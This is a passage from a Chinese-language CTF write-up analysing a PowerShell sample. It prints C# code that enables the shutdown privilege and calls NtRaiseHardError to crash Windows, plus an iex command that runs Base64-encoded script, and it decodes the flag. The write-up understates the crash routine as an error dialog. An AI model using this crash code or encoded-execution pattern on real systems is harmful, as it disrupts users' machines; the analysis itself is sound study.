12        NtRaiseHardError(0xc0000022, 0, 0, IntPtr.Zero, 6, out r);
13    }
14}
```

- 使用 `DllImport` 调用 Windows 内核函数 `ntdll.dll`。
- `RtlAdjustPrivilege(19, ...)`：启用 `SeShutdownPrivilege` 权限（关机权限）。
- `NtRaiseHardError(...)`：强制弹出一个系统级错误对话框。

powershell

```powershell
1$eZic = New-Object System.CodeDom.Compiler.CompilerParameters
2$eZic.CompilerOptions='/unsafe'
3$eZic.ReferencedAssemblies.Add("System.dll")
4$eZia = Add-Type -TypeDefinition $eZis -Language CSharp -PassThru -CompilerParameters $eZic
5[X]::Shot()
```

- 创建了一个 `.NET` 编译器参数对象。
- 添加引用 `System.dll`
- 使用 `Add-Type` 将上面定义的 C# 类编译进当前 PowerShell 会话。
- 然后调用 `[X]::Shot()` 执行提权。

powershell

```powershell
1iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("W1N5c3RlbS5FbnZpcm9ubWVudF06OlNldEVudmlyb25tZW50VmFyaWFibGUoImZsYWciLCAiZmxhZ3s3Mzc0NTBhMjhmMzZlMWZkODA4ZTRlZDk5ZjJkODFlMH0iLCAiUHJvY2VzcyIpCg==")))
```

Base64 解码并执行另一段命令。Base64 解码过程见[CyberChef](https://gchq.github.io/CyberChef/#recipe=From_Base64('A-Za-z0-9%2B/%3D',true,false)&input=VzFONWMzUmxiUzVGYm5acGNtOXViV1Z1ZEYwNk9sTmxkRVZ1ZG1seWIyNXRaVzUwVm1GeWFXRmliR1VvSW1ac1lXY2lMQ0FpWm14aFozczNNemMwTlRCaE1qaG1NelpsTVdaa09EQTRaVFJsWkRrNVpqSmtPREZsTUgwaUxDQWlVSEp2WTJWemN5SXBDZz09)，结果如下：

text

```
1[System.Environment]::SetEnvironmentVariable("flag", "flag{737450a28f36e1fd808e4ed99f2d81e0}", "Process")
```

- 设置一个名为 `flag` 的环境变量，值为一个 flag 字符串。
- 作用域为当前进程（“Process”），不会影响系统其他部分。

flag

```
🚩flag{737450a28f36e1fd808e4ed99f2d81e0}
```
